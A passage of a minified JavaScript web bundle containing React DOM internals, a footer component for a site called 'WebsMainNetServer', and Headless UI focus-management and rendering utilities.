      : ((e = Object.keys(e).join(",")), Error(E(268, e)));
  return (e = mc(t)), (e = e === null ? null : e.stateNode), e;
};
Me.flushSync = function (e) {
  return mn(e);
};
Me.hydrate = function (e, t, n) {
  if (!xa(t)) throw Error(E(200));
  return ba(null, e, t, !0, n);
};
Me.hydrateRoot = function (e, t, n) {
  if (!es(e)) throw Error(E(405));
  var r = (n != null && n.hydratedSources) || null,
    l = !1,
    a = "",
    o = Kd;
  if (
    (n != null &&
      (n.unstable_strictMode === !0 && (l = !0),
      n.identifierPrefix !== void 0 && (a = n.identifierPrefix),
      n.onRecoverableError !== void 0 && (o = n.onRecoverableError)),
    (t = Qd(t, null, e, 1, n ?? null, l, !1, a, o)),
    (e[bt] = t.current),
    Rr(e),
    r)
  )
    for (e = 0; e < r.length; e++)
      (n = r[e]),
        (l = n._getVersion),
        (l = l(n._source)),
        t.mutableSourceEagerHydrationData == null
          ? (t.mutableSourceEagerHydrationData = [n, l])
          : t.mutableSourceEagerHydrationData.push(n, l);
  return new wa(t);
};
Me.render = function (e, t, n) {
  if (!xa(t)) throw Error(E(200));
  return ba(null, e, t, !1, n);
};
Me.unmountComponentAtNode = function (e) {
  if (!xa(e)) throw Error(E(40));
  return e._reactRootContainer
    ? (mn(function () {
        ba(null, null, e, !1, function () {
          (e._reactRootContainer = null), (e[bt] = null);
        });
      }),
      !0)
    : !1;
};
Me.unstable_batchedUpdates = Ki;
Me.unstable_renderSubtreeIntoContainer = function (e, t, n, r) {
  if (!xa(n)) throw Error(E(200));
  if (e == null || e._reactInternals === void 0) throw Error(E(38));
  return ba(e, t, n, !1, r);
};
Me.version = "18.2.0-next-9e3b772b8-20220608";
function Yd() {
  if (
    !(
      typeof __REACT_DEVTOOLS_GLOBAL_HOOK__ > "u" ||
      typeof __REACT_DEVTOOLS_GLOBAL_HOOK__.checkDCE != "function"
    )
  )
    try {
      __REACT_DEVTOOLS_GLOBAL_HOOK__.checkDCE(Yd);
    } catch (e) {
      console.error(e);
    }
}
Yd(), (Qu.exports = Me);
var Gd = Qu.exports,
  Cu = Gd;
(oo.createRoot = Cu.createRoot), (oo.hydrateRoot = Cu.hydrateRoot);
const Gm = () => {
  const e = [
    { name: "Twitter", link: "#" },
    { name: "Discord", link: "#" },
    { name: "GitHub", link: "#" },
    { name: "Mirror", link: "#" },
  ];
  return f.jsx("footer", {
    className: "bg-black rounded-lg shadow",
    children: f.jsxs("div", {
      className: "w-full max-w-screen-xl mx-auto p-4 md:py-8",
      children: [
        f.jsxs("div", {
          className: "sm:flex sm:items-center sm:justify-between",
          children: [
            f.jsxs("a", {
              href: "#",
              className:
                "flex items-center mb-4 sm:mb-0 space-x-3 rtl:space-x-reverse",
              children: [
                f.jsx("img", {
                  src: "/apex.png",
                  className: "h-8",
                  alt: "Flowbite Logo",
                }),
                f.jsx("span", {
                  className: "self-center text-2xl font-bold whitespace-nowrap",
                  children: "WebsMainNetServer",
                }),
              ],
            }),
            f.jsx("ul", {
              className:
                "flex flex-wrap items-center mb-6 text-sm font-medium text-gray-500 sm:mb-0",
              children: e.map((t) =>
                f.jsx(
                  "li",
                  {
                    children: f.jsx("a", {
                      href: t.link,
                      className: "hover:underline me-4 md:me-6",
                      children: t.name,
                    }),
                  },
                  t.name
                )
              ),
            }),
          ],
        }),
        f.jsx("hr", { className: "my-6 border-gray-600 sm:mx-auto  lg:my-8" }),
        f.jsxs("span", {
          className: "block text-sm text-gray-500 sm:text-center",
          children: [
            "© ",
            new Date().getFullYear() + " ",
            f.jsx("a", {
              href: "#",
              className: "hover:underline",
              children: "WebsMainNetServer™",
            }),
            ". All Rights Reserved.",
          ],
        }),
      ],
    }),
  });
};
var Xm = Object.defineProperty,
  Zm = (e, t, n) =>
    t in e
      ? Xm(e, t, { enumerable: !0, configurable: !0, writable: !0, value: n })
      : (e[t] = n),
  Ja = (e, t, n) => (Zm(e, typeof t != "symbol" ? t + "" : t, n), n);
let Jm = class {
    constructor() {
      Ja(this, "current", this.detect()),
        Ja(this, "handoffState", "pending"),
        Ja(this, "currentId", 0);
    }
    set(t) {
      this.current !== t &&
        ((this.handoffState = "pending"),
        (this.currentId = 0),
        (this.current = t));
    }
    reset() {
      this.set(this.detect());
    }
    nextId() {
      return ++this.currentId;
    }
    get isServer() {
      return this.current === "server";
    }
    get isClient() {
      return this.current === "client";
    }
    detect() {
      return typeof window > "u" || typeof document > "u" ? "server" : "client";
    }
    handoff() {
      this.handoffState === "pending" && (this.handoffState = "complete");
    }
    get isHandoffComplete() {
      return this.handoffState === "complete";
    }
  },
  wt = new Jm(),
  te = (e, t) => {
    wt.isServer ? p.useEffect(e, t) : p.useLayoutEffect(e, t);
  };
function He(e) {
  let t = p.useRef(e);
  return (
    te(() => {
      t.current = e;
    }, [e]),
    t
  );
}
let _ = function (e) {
  let t = He(e);
  return $.useCallback((...n) => t.current(...n), [t]);
};
function Xr(e) {
  typeof queueMicrotask == "function"
    ? queueMicrotask(e)
    : Promise.resolve()
        .then(e)
        .catch((t) =>
          setTimeout(() => {
            throw t;
          })
        );
}
function at() {
  let e = [],
    t = {
      addEventListener(n, r, l, a) {
        return (
          n.addEventListener(r, l, a),
          t.add(() => n.removeEventListener(r, l, a))
        );
      },
      requestAnimationFrame(...n) {
        let r = requestAnimationFrame(...n);
        return t.add(() => cancelAnimationFrame(r));
      },
      nextFrame(...n) {
        return t.requestAnimationFrame(() => t.requestAnimationFrame(...n));
      },
      setTimeout(...n) {
        let r = setTimeout(...n);
        return t.add(() => clearTimeout(r));
      },
      microTask(...n) {
        let r = { current: !0 };
        return (
          Xr(() => {
            r.current && n[0]();
          }),
          t.add(() => {
            r.current = !1;
          })
        );
      },
      style(n, r, l) {
        let a = n.style.getPropertyValue(r);
        return (
          Object.assign(n.style, { [r]: l }),
          this.add(() => {
            Object.assign(n.style, { [r]: a });
          })
        );
      },
      group(n) {
        let r = at();
        return n(r), this.add(() => r.dispose());
      },
      add(n) {
        return (
          e.push(n),
          () => {
            let r = e.indexOf(n);
            if (r >= 0) for (let l of e.splice(r, 1)) l();
          }
        );
      },
      dispose() {
        for (let n of e.splice(0)) n();
      },
    };
  return t;
}
function Zr() {
  let [e] = p.useState(at);
  return p.useEffect(() => () => e.dispose(), [e]), e;
}
function qm() {
  let e = typeof document > "u";
  return "useSyncExternalStore" in Nr
    ? ((t) => t.useSyncExternalStore)(Nr)(
        () => () => {},
        () => !1,
        () => !e
      )
    : !1;
}
function Xn() {
  let e = qm(),
    [t, n] = p.useState(wt.isHandoffComplete);
  return (
    t && wt.isHandoffComplete === !1 && n(!1),
    p.useEffect(() => {
      t !== !0 && n(!0);
    }, [t]),
    p.useEffect(() => wt.handoff(), []),
    e ? !1 : t
  );
}
var Pu;
let Oe =
  (Pu = $.useId) != null
    ? Pu
    : function () {
        let e = Xn(),
          [t, n] = $.useState(e ? () => wt.nextId() : null);
        return (
          te(() => {
            t === null && n(wt.nextId());
          }, [t]),
          t != null ? "" + t : void 0
        );
      };
function H(e, t, ...n) {
  if (e in t) {
    let l = t[e];
    return typeof l == "function" ? l(...n) : l;
  }
  let r = new Error(
    `Tried to handle "${e}" but there is no handler defined. Only defined handlers are: ${Object.keys(
      t
    )
      .map((l) => `"${l}"`)
      .join(", ")}.`
  );
  throw (Error.captureStackTrace && Error.captureStackTrace(r, H), r);
}
function Zn(e) {
  return wt.isServer
    ? null
    : e instanceof Node
    ? e.ownerDocument
    : e != null && e.hasOwnProperty("current") && e.current instanceof Node
    ? e.current.ownerDocument
    : document;
}
let ei = [
  "[contentEditable=true]",
  "[tabindex]",
  "a[href]",
  "area[href]",
  "button:not([disabled])",
  "iframe",
  "input:not([disabled])",
  "select:not([disabled])",
  "textarea:not([disabled])",
]
  .map((e) => `${e}:not([tabindex='-1'])`)
  .join(",");
var oe = ((e) => (
    (e[(e.First = 1)] = "First"),
    (e[(e.Previous = 2)] = "Previous"),
    (e[(e.Next = 4)] = "Next"),
    (e[(e.Last = 8)] = "Last"),
    (e[(e.WrapAround = 16)] = "WrapAround"),
    (e[(e.NoScroll = 32)] = "NoScroll"),
    e
  ))(oe || {}),
  $n = ((e) => (
    (e[(e.Error = 0)] = "Error"),
    (e[(e.Overflow = 1)] = "Overflow"),
    (e[(e.Success = 2)] = "Success"),
    (e[(e.Underflow = 3)] = "Underflow"),
    e
  ))($n || {}),
  e1 = ((e) => (
    (e[(e.Previous = -1)] = "Previous"), (e[(e.Next = 1)] = "Next"), e
  ))(e1 || {});
function Xd(e = document.body) {
  return e == null
    ? []
    : Array.from(e.querySelectorAll(ei)).sort((t, n) =>
        Math.sign(
          (t.tabIndex || Number.MAX_SAFE_INTEGER) -
            (n.tabIndex || Number.MAX_SAFE_INTEGER)
        )
      );
}
var ts = ((e) => (
  (e[(e.Strict = 0)] = "Strict"), (e[(e.Loose = 1)] = "Loose"), e
))(ts || {});
function ns(e, t = 0) {
  var n;
  return e === ((n = Zn(e)) == null ? void 0 : n.body)
    ? !1
    : H(t, {
        0() {
          return e.matches(ei);
        },
        1() {
          let r = e;
          for (; r !== null; ) {
            if (r.matches(ei)) return !0;
            r = r.parentElement;
          }
          return !1;
        },
      });
}
function Zd(e) {
  let t = Zn(e);
  at().nextFrame(() => {
    t && !ns(t.activeElement, 0) && Bt(e);
  });
}
var t1 = ((e) => (
  (e[(e.Keyboard = 0)] = "Keyboard"), (e[(e.Mouse = 1)] = "Mouse"), e
))(t1 || {});
typeof window < "u" &&
  typeof document < "u" &&
  (document.addEventListener(
    "keydown",
    (e) => {
      e.metaKey ||
        e.altKey ||
        e.ctrlKey ||
        (document.documentElement.dataset.headlessuiFocusVisible = "");
    },
    !0
  ),
  document.addEventListener(
    "click",
    (e) => {
      e.detail === 1
        ? delete document.documentElement.dataset.headlessuiFocusVisible
        : e.detail === 0 &&
          (document.documentElement.dataset.headlessuiFocusVisible = "");
    },
    !0
  ));
function Bt(e) {
  e == null || e.focus({ preventScroll: !0 });
}
let n1 = ["textarea", "input"].join(",");
function r1(e) {
  var t, n;
  return (n =
    (t = e == null ? void 0 : e.matches) == null ? void 0 : t.call(e, n1)) !=
    null
    ? n
    : !1;
}
function ln(e, t = (n) => n) {
  return e.slice().sort((n, r) => {
    let l = t(n),
      a = t(r);
    if (l === null || a === null) return 0;
    let o = l.compareDocumentPosition(a);
    return o & Node.DOCUMENT_POSITION_FOLLOWING
      ? -1
      : o & Node.DOCUMENT_POSITION_PRECEDING
      ? 1
      : 0;
  });
}
function l1(e, t) {
  return et(Xd(), t, { relativeTo: e });
}
function et(
  e,
  t,
  { sorted: n = !0, relativeTo: r = null, skipElements: l = [] } = {}
) {
  let a = Array.isArray(e)
      ? e.length > 0
        ? e[0].ownerDocument
        : document
      : e.ownerDocument,
    o = Array.isArray(e) ? (n ? ln(e) : e) : Xd(e);
  l.length > 0 && o.length > 1 && (o = o.filter((y) => !l.includes(y))),
    (r = r ?? a.activeElement);
  let i = (() => {
      if (t & 5) return 1;
      if (t & 10) return -1;
      throw new Error(
        "Missing Focus.First, Focus.Previous, Focus.Next or Focus.Last"
      );
    })(),
    s = (() => {
      if (t & 1) return 0;
      if (t & 2) return Math.max(0, o.indexOf(r)) - 1;
      if (t & 4) return Math.max(0, o.indexOf(r)) + 1;
      if (t & 8) return o.length - 1;
      throw new Error(
        "Missing Focus.First, Focus.Previous, Focus.Next or Focus.Last"
      );
    })(),
    u = t & 32 ? { preventScroll: !0 } : {},
    d = 0,
    v = o.length,
    g;
  do {
    if (d >= v || d + v <= 0) return 0;
    let y = s + d;
    if (t & 16) y = (y + v) % v;
    else {
      if (y < 0) return 3;
      if (y >= v) return 1;
    }
    (g = o[y]), g == null || g.focus(u), (d += i);
  } while (g !== a.activeElement);
  return t & 6 && r1(g) && g.select(), 2;
}
function Jd() {
  return (
    /iPhone/gi.test(window.navigator.platform) ||
    (/Mac/gi.test(window.navigator.platform) &&
      window.navigator.maxTouchPoints > 0)
  );
}
function a1() {
  return /Android/gi.test(window.navigator.userAgent);
}
function o1() {
  return Jd() || a1();
}
function wl(e, t, n) {
  let r = He(t);
  p.useEffect(() => {
    function l(a) {
      r.current(a);
    }
    return (
      document.addEventListener(e, l, n),
      () => document.removeEventListener(e, l, n)
    );
  }, [e, n]);
}
function qd(e, t, n) {
  let r = He(t);
  p.useEffect(() => {
    function l(a) {
      r.current(a);
    }
    return (
      window.addEventListener(e, l, n),
      () => window.removeEventListener(e, l, n)
    );
  }, [e, n]);
}
function ef(e, t, n = !0) {
  let r = p.useRef(!1);
  p.useEffect(() => {
    requestAnimationFrame(() => {
      r.current = n;
    });
  }, [n]);
  function l(o, i) {
    if (!r.current || o.defaultPrevented) return;
    let s = i(o);
    if (s === null || !s.getRootNode().contains(s) || !s.isConnected) return;
    let u = (function d(v) {
      return typeof v == "function"
        ? d(v())
        : Array.isArray(v) || v instanceof Set
        ? v
        : [v];
    })(e);
    for (let d of u) {
      if (d === null) continue;
      let v = d instanceof HTMLElement ? d : d.current;
      if (
        (v != null && v.contains(s)) ||
        (o.composed && o.composedPath().includes(v))
      )
        return;
    }
    return !ns(s, ts.Loose) && s.tabIndex !== -1 && o.preventDefault(), t(o, s);
  }
  let a = p.useRef(null);
  wl(
    "pointerdown",
    (o) => {
      var i, s;
      r.current &&
        (a.current =
          ((s = (i = o.composedPath) == null ? void 0 : i.call(o)) == null
            ? void 0
            : s[0]) || o.target);
    },
    !0
  ),
    wl(
      "mousedown",
      (o) => {
        var i, s;
        r.current &&
          (a.current =
            ((s = (i = o.composedPath) == null ? void 0 : i.call(o)) == null
              ? void 0
              : s[0]) || o.target);
      },
      !0
    ),
    wl(
      "click",
      (o) => {
        o1() || (a.current && (l(o, () => a.current), (a.current = null)));
      },
      !0
    ),
    wl(
      "touchend",
      (o) => l(o, () => (o.target instanceof HTMLElement ? o.target : null)),
      !0
    ),
    qd(
      "blur",
      (o) =>
        l(o, () =>
          window.document.activeElement instanceof HTMLIFrameElement
            ? window.document.activeElement
            : null
        ),
      !0
    );
}
function Jn(...e) {
  return p.useMemo(() => Zn(...e), [...e]);
}
function Tu(e) {
  var t;
  if (e.type) return e.type;
  let n = (t = e.as) != null ? t : "button";
  if (typeof n == "string" && n.toLowerCase() === "button") return "button";
}
function rs(e, t) {
  let [n, r] = p.useState(() => Tu(e));
  return (
    te(() => {
      r(Tu(e));
    }, [e.type, e.as]),
    te(() => {
      n ||
        (t.current &&
          t.current instanceof HTMLButtonElement &&
          !t.current.hasAttribute("type") &&
          r("button"));
    }, [n, t]),
    n
  );
}
let tf = Symbol();
function nf(e, t = !0) {
  return Object.assign(e, { [tf]: t });
}
function q(...e) {
  let t = p.useRef(e);
  p.useEffect(() => {
    t.current = e;
  }, [e]);
  let n = _((r) => {
    for (let l of t.current)
      l != null && (typeof l == "function" ? l(r) : (l.current = r));
  });
  return e.every((r) => r == null || (r == null ? void 0 : r[tf])) ? void 0 : n;
}
function Lu(e) {
  return [e.screenX, e.screenY];
}
function i1() {
  let e = p.useRef([-1, -1]);
  return {
    wasMoved(t) {
      let n = Lu(t);
      return e.current[0] === n[0] && e.current[1] === n[1]
        ? !1
        : ((e.current = n), !0);
    },
    update(t) {
      e.current = Lu(t);
    },
  };
}
function s1({ container: e, accept: t, walk: n, enabled: r = !0 }) {
  let l = p.useRef(t),
    a = p.useRef(n);
  p.useEffect(() => {
    (l.current = t), (a.current = n);
  }, [t, n]),
    te(() => {
      if (!e || !r) return;
      let o = Zn(e);
      if (!o) return;
      let i = l.current,
        s = a.current,
        u = Object.assign((v) => i(v), { acceptNode: i }),
        d = o.createTreeWalker(e, NodeFilter.SHOW_ELEMENT, u, !1);
      for (; d.nextNode(); ) s(d.currentNode);
    }, [e, r, l, a]);
}
function ls(e, t) {
  let n = p.useRef([]),
    r = _(e);
  p.useEffect(() => {
    let l = [...n.current];
    for (let [a, o] of t.entries())
      if (n.current[a] !== o) {
        let i = r(t, l);
        return (n.current = t), i;
      }
  }, [r, ...t]);
}
function ra(...e) {
  return Array.from(
    new Set(e.flatMap((t) => (typeof t == "string" ? t.split(" ") : [])))
  )
    .filter(Boolean)
    .join(" ");
}
var dt = ((e) => (
    (e[(e.None = 0)] = "None"),
    (e[(e.RenderStrategy = 1)] = "RenderStrategy"),
    (e[(e.Static = 2)] = "Static"),
    e
  ))(dt || {}),
  Rt = ((e) => (
    (e[(e.Unmount = 0)] = "Unmount"), (e[(e.Hidden = 1)] = "Hidden"), e
  ))(Rt || {});
function G({
  ourProps: e,
  theirProps: t,
  slot: n,
  defaultTag: r,
  features: l,
  visible: a = !0,
  name: o,
  mergeRefs: i,
}) {
  i = i ?? u1;
  let s = lf(t, e);
  if (a) return xl(s, n, r, o, i);
  let u = l ?? 0;
  if (u & 2) {
    let { static: d = !1, ...v } = s;
    if (d) return xl(v, n, r, o, i);
  }
  if (u & 1) {
    let { unmount: d = !0, ...v } = s;
    return H(d ? 0 : 1, {
      0() {
        return null;
      },
      1() {
        return xl({ ...v, hidden: !0, style: { display: "none" } }, n, r, o, i);
      },
    });
  }
  return xl(s, n, r, o, i);
}
function xl(e, t = {}, n, r, l) {
  let {
      as: a = n,
      children: o,
      refName: i = "ref",
      ...s
    } = qa(e, ["unmount", "static"]),
    u = e.ref !== void 0 ? { [i]: e.ref } : {},
    d = typeof o == "function" ? o(t) : o;
  "className" in s &&
    s.className &&
    typeof s.className == "function" &&
    (s.className = s.className(t));
  let v = {};
  if (t) {
    let g = !1,
      y = [];
    for (let [w, x] of Object.entries(t))
      typeof x == "boolean" && (g = !0), x === !0 && y.push(w);
    g && (v["data-headlessui-state"] = y.join(" "));
  }
  if (a === p.Fragment && Object.keys(ju(s)).length > 0) {
    if (!p.isValidElement(d) || (Array.isArray(d) && d.length > 1))
      throw new Error(
        [
          'Passing props on "Fragment"!',
          "",
          `The current component <${r} /> is rendering a "Fragment".`,
          "However we need to passthrough the following props:",
          Object.keys(s).map((x) => `  - ${x}`).join(`
`),
          "",
          "You can apply a few solutions:",
          [
            'Add an `as="..."` prop, to ensure that we render an actual element instead of a "Fragment".',
            "Render a single element as the child so that we can forward the props onto that element.",
          ].map((x) => `  - ${x}`).join(`
`),
        ].join(`
`)
      );
    let g = d.props,
      y =
        typeof (g == null ? void 0 : g.className) == "function"
          ? (...x) => ra(g == null ? void 0 : g.className(...x), s.className)
          : ra(g == null ? void 0 : g.className, s.className),
      w = y ? { className: y } : {};
    return p.cloneElement(
      d,
      Object.assign(
        {},
        lf(d.props, ju(qa(s, ["ref"]))),
        v,
        u,
        { ref: l(d.ref, u.ref) },
        w
      )
    );
  }
  return p.createElement(
    a,
    Object.assign(
      {},
      qa(s, ["ref"]),
      a !== p.Fragment && u,
      a !== p.Fragment && v
    ),
    d
  );
}
function rf() {
  let e = p.useRef([]),
    t = p.useCallback((n) => {
      for (let r of e.current)
        r != null && (typeof r == "function" ? r(n) : (r.current = n));
    }, []);
  return (...n) => {
    if (!n.every((r) => r == null)) return (e.current = n), t;
  };
}
function u1(...e) {
  return e.every((t) => t == null)
    ? void 0
    : (t) => {
        for (let n of e)
          n != null && (typeof n == "function" ? n(t) : (n.current = t));
      };
}
function lf(...e) {
  if (e.length === 0) return {};
  if (e.length === 1) return e[0];
  let t = {},
    n = {};
  for (let r of e)
    for (let l in r)
      l.startsWith("on") && typeof r[l] == "function"
        ? (n[l] != null || (n[l] = []), n[l].push(r[l]))
        : (t[l] = r[l]);
  if (t.disabled || t["aria-disabled"])
    return Object.assign(
      t,
      Object.fromEntries(Object.keys(n).map((r) => [r, void 0]))
    );
  for (let r in n)
    Object.assign(t, {
      [r](l, ...a) {
        let o = n[r];
        for (let i of o) {
          if (
            (l instanceof Event ||
              (l == null ? void 0 : l.nativeEvent) instanceof Event) &&
            l.defaultPrevented
          )
            return;
          i(l, ...a);
        }
      },
    });
  return t;
}
function K(e) {
  var t;
  return Object.assign(p.forwardRef(e), {
    displayName: (t = e.displayName) != null ? t : e.name,
  });
}
function ju(e) {
  let t = Object.assign({}, e);
  for (let n in t) t[n] === void 0 && delete t[n];
  return t;
}
function qa(e, t = []) {
  let n = Object.assign({}, e);
  for (let r of t) r in n && delete n[r];
  return n;
}
let c1 = "div";
var Br = ((e) => (
  (e[(e.None = 1)] = "None"),
  (e[(e.Focusable = 2)] = "Focusable"),
  (e[(e.Hidden = 4)] = "Hidden"),
  e
))(Br || {});
function d1(e, t) {
  var n;
  let { features: r = 1, ...l } = e,
    a = {
      ref: t,
      "aria-hidden":
        (r & 2) === 2 ? !0 : (n = l["aria-hidden"]) != null ? n : void 0,
      style: {
        position: "fixed",
        top: 1,
        left: 1,
        width: 1,
        height: 0,
        padding: 0,
        margin: -1,
        overflow: "hidden",
        clip: "rect(0, 0, 0, 0)",
        whiteSpace: "nowrap",
        borderWidth: "0",
        ...((r & 4) === 4 && (r & 2) !== 2 && { display: "none" }),
      },
    };
  return G({
    ourProps: a,
    theirProps: l,
    slot: {},
    defaultTag: c1,
    name: "Hidden",
  });
}
let Hr = K(d1),
  as = p.createContext(null);
as.displayName = "OpenClosedContext";
var re = ((e) => (
  (e[(e.Open = 1)] = "Open"),
  (e[(e.Closed = 2)] = "Closed"),
  (e[(e.Closing = 4)] = "Closing"),
  (e[(e.Opening = 8)] = "Opening"),
  e
))(re || {});
function Jr() {
  return p.useContext(as);
}
function os({ value: e, children: t }) {
  return $.createElement(as.Provider, { value: e }, t);
}
function f1(e) {
  function t() {
    document.readyState !== "loading" &&
      (e(), document.removeEventListener("DOMContentLoaded", t));
  }
  typeof window < "u" &&
    typeof document < "u" &&
    (document.addEventListener("DOMContentLoaded", t), t());
}
let $t = [];
f1(() => {
  function e(t) {
    t.target instanceof HTMLElement &&
      t.target !== document.body &&
      $t[0] !== t.target &&
      ($t.unshift(t.target),
      ($t = $t.filter((n) => n != null && n.isConnected)),
      $t.splice(10));
  }
  window.addEventListener("click", e, { capture: !0 }),
    window.addEventListener("mousedown", e, { capture: !0 }),
    window.addEventListener("focus", e, { capture: !0 }),
    document.body.addEventListener("click", e, { capture: !0 }),
    document.body.addEventListener("mousedown", e, { capture: !0 }),
    document.body.addEventListener("focus", e, { capture: !0 });
});
function is(e) {
  let t = e.parentElement,
    n = null;
  for (; t && !(t instanceof HTMLFieldSetElement); )
    t instanceof HTMLLegendElement && (n = t), (t = t.parentElement);
  let r = (t == null ? void 0 : t.getAttribute("disabled")) === "";
  return r && p1(n) ? !1 : r;
}
function p1(e) {
  if (!e) return !1;
  let t = e.previousElementSibling;
  for (; t !== null; ) {
    if (t instanceof HTMLLegendElement) return !1;
    t = t.previousElementSibling;
  }
  return !0;
}
function m1(e) {
  throw new Error("Unexpected object: " + e);
}
var tt = ((e) => (
  (e[(e.First = 0)] = "First"),
  (e[(e.Previous = 1)] = "Previous"),
  (e[(e.Next = 2)] = "Next"),
  (e[(e.Last = 3)] = "Last"),
  (e[(e.Specific = 4)] = "Specific"),
  (e[(e.Nothing = 5)] = "Nothing"),
  e
))(tt || {});
function h1(e, t) {
  let n = t.resolveItems();
  if (n.length <= 0) return null;
  let r = t.resolveActiveIndex(),
    l = r ?? -1;
  switch (e.focus) {
    case 0: {
      for (let a = 0; a < n.length; ++a)
        if (!t.resolveDisabled(n[a], a, n)) return a;
      return r;
    }
    case 1: {
      for (let a = l - 1; a >= 0; --a)
        if (!t.resolveDisabled(n[a], a, n)) return a;
      return r;
    }
    case 2: {
      for (let a = l + 1; a < n.length; ++a)
        if (!t.resolveDisabled(n[a], a, n)) return a;
      return r;
    }
    case 3: {
      for (let a = n.length - 1; a >= 0; --a)
        if (!t.resolveDisabled(n[a], a, n)) return a;
      return r;
    }
    case 4: {
      for (let a = 0; a < n.length; ++a)
        if (t.resolveId(n[a], a, n) === e.id) return a;
      return r;
    }
    case 5:
      return null;
    default:
      m1(e);
  }
}
var D = ((e) => (
  (e.Space = " "),
  (e.Enter = "Enter"),
  (e.Escape = "Escape"),
  (e.Backspace = "Backspace"),
  (e.Delete = "Delete"),
  (e.ArrowLeft = "ArrowLeft"),
  (e.ArrowUp = "ArrowUp"),
  (e.ArrowRight = "ArrowRight"),
  (e.ArrowDown = "ArrowDown"),
  (e.Home = "Home"),
  (e.End = "End"),
  (e.PageUp = "PageUp"),
  (e.PageDown = "PageDown"),
  (e.Tab = "Tab"),
  e
))(D || {});
function af(e, t, n, r) {
  let l = He(n);
  p.useEffect(() => {
    e = e ?? window;
    function a(o) {
      l.current(o);
    }
    return e.addEventListener(t, a, r), () => e.removeEventListener(t, a, r);
  }, [e, t, r]);
}
function qn() {
  let e = p.useRef(!1);
  return (
    te(
      () => (
        (e.current = !0),
        () => {
          e.current = !1;
        }
      ),
      []
    ),
    e
  );
}
function of(e) {
  let t = _(e),
    n = p.useRef(!1);
  p.useEffect(
    () => (
      (n.current = !1),
      () => {
        (n.current = !0),
          Xr(() => {
            n.current && t();
          });
      }
    ),
    [t]
  );
}
var hr = ((e) => (
  (e[(e.Forwards = 0)] = "Forwards"), (e[(e.Backwards = 1)] = "Backwards"), e
))(hr || {});
function v1() {
  let e = p.useRef(0);
  return (
    qd(
      "keydown",
      (t) => {
        t.key === "Tab" && (e.current = t.shiftKey ? 1 : 0);
      },
      !0
    ),
    e
  );
}
function sf(e) {
  if (!e) return new Set();
  if (typeof e == "function") return new Set(e());
  let t = new Set();
  for (let n of e.current) n.current instanceof HTMLElement && t.add(n.current);
  return t;
}
let g1 = "div";
var uf = ((e) => (
  (e[(e.None = 1)] = "None"),
  (e[(e.InitialFocus = 2)] = "InitialFocus"),
  (e[(e.TabLock = 4)] = "TabLock"),
  (e[(e.FocusLock = 8)] = "FocusLock"),
  (e[(e.RestoreFocus = 16)] = "RestoreFocus"),
  (e[(e.All = 30)] = "All"),
  e
))(uf || {});
function y1(e, t) {
  let n = p.useRef(null),
    r = q(n, t),
    { initialFocus: l, containers: a, features: o = 30, ...i } = e;
  Xn() || (o = 1);
  let s = Jn(n);
  b1({ ownerDocument: s }, !!(o & 16));
  let u = k1({ ownerDocument: s, container: n, initialFocus: l }, !!(o & 2));
  S1(
    { ownerDocument: s, container: n, containers: a, previousActiveElement: u },
    !!(o & 8)
  );
  let d = v1(),
    v = _((x) => {
      let k = n.current;
      k &&
        ((m) => m())(() => {
          H(d.current, {
            [hr.Forwards]: () => {
              et(k, oe.First, { skipElements: [x.relatedTarget] });
            },
            [hr.Backwards]: () => {
              et(k, oe.Last, { skipElements: [x.relatedTarget] });
            },
          });
        });
    }),
    g = Zr(),
    y = p.useRef(!1),
    w = {
      ref: r,
      onKeyDown(x) {
        x.key == "Tab" &&
          ((y.current = !0),
          g.requestAnimationFrame(() => {
            y.current = !1;
          }));
      },
      onBlur(x) {
        let k = sf(a);
        n.current instanceof HTMLElement && k.add(n.current);
        let m = x.relatedTarget;
        m instanceof HTMLElement &&
          m.dataset.headlessuiFocusGuard !== "true" &&
          (cf(k, m) ||
            (y.current
              ? et(
                  n.current,
                  H(d.current, {
                    [hr.Forwards]: () => oe.Next,
                    [hr.Backwards]: () => oe.Previous,
                  }) | oe.WrapAround,
                  { relativeTo: x.target }
                )
              : x.target instanceof HTMLElement && Bt(x.target)));
      },
    };
  return $.createElement(
    $.Fragment,
    null,
    !!(o & 4) &&
      $.createElement(Hr, {
        as: "button",
        type: "button",
        "data-headlessui-focus-guard": !0,
        onFocus: v,
        features: Br.Focusable,
      }),
    G({ ourProps: w, theirProps: i, defaultTag: g1, name: "FocusTrap" }),
    !!(o & 4) &&
      $.createElement(Hr, {
        as: "button",
        type: "button",
        "data-headlessui-focus-guard": !0,
        onFocus: v,
        features: Br.Focusable,
      })
  );
}
let w1 = K(y1),
  sr = Object.assign(w1, { features: uf });
function x1(e = !0) {
  let t = p.useRef($t.slice());
  return (
    ls(
      ([n], [r]) => {
        r === !0 &&
          n === !1 &&
          Xr(() => {
            t.current.splice(0);
          }),
          r === !1 && n === !0 && (t.current = $t.slice());
      },
      [e, $t, t]
    ),
    _(() => {
      var n;
      return (n = t.current.find((r) => r != null && r.isConnected)) != null
        ? n
        : null;
    })
  );
}
function b1({ ownerDocument: e }, t) {
  let n = x1(t);
  ls(() => {
    t ||
      ((e == null ? void 0 : e.activeElement) ===
        (e == null ? void 0 : e.body) &&
        Bt(n()));
  }, [t]),
    of(() => {
      t && Bt(n());
    });
}
function k1({ ownerDocument: e, container: t, initialFocus: n }, r) {
  let l = p.useRef(null),
    a = qn();
  return (
    ls(() => {
      if (!r) return;
      let o = t.current;
      o &&
        Xr(() => {
          if (!a.current) return;
          let i = e == null ? void 0 : e.activeElement;
          if (n != null && n.current) {
            if ((n == null ? void 0 : n.current) === i) {
              l.current = i;
              return;
            }
          } else if (o.contains(i)) {
            l.current = i;
            return;
          }
          n != null && n.current
            ? Bt(n.current)
            : et(o, oe.First) === $n.Error &&
              console.warn(
                "There are no focusable elements inside the <FocusTrap />"
              ),
            (l.current = e == null ? void 0 : e.activeElement);
        });
    }, [r]),
    l
  );
}
function S1(
  { ownerDocument: e, container: t, containers: n, previousActiveElement: r },
  l
) {
  let a = qn();
  af(
    e == null ? void 0 : e.defaultView,
    "focus",
    (o) => {
      if (!l || !a.current) return;
      let i = sf(n);
      t.current instanceof HTMLElement && i.add(t.current);
      let s = r.current;
      if (!s) return;
      let u = o.target;
      u && u instanceof HTMLElement
        ? cf(i, u)
          ? ((r.current = u), Bt(u))
          : (o.preventDefault(), o.stopPropagation(), Bt(s))
        : Bt(r.current);
    },
    !0
  );
}
function cf(e, t) {
  for (let n of e) if (n.contains(t)) return !0;
  return !1;
}
let df = p.createContext(!1);
function E1() {
  return p.useContext(df);
}
function ti(e) {
  return $.createElement(df.Provider, { value: e.force }, e.children);
}
function N1(e) {
  let t = E1(),
    n = p.useContext(ff),
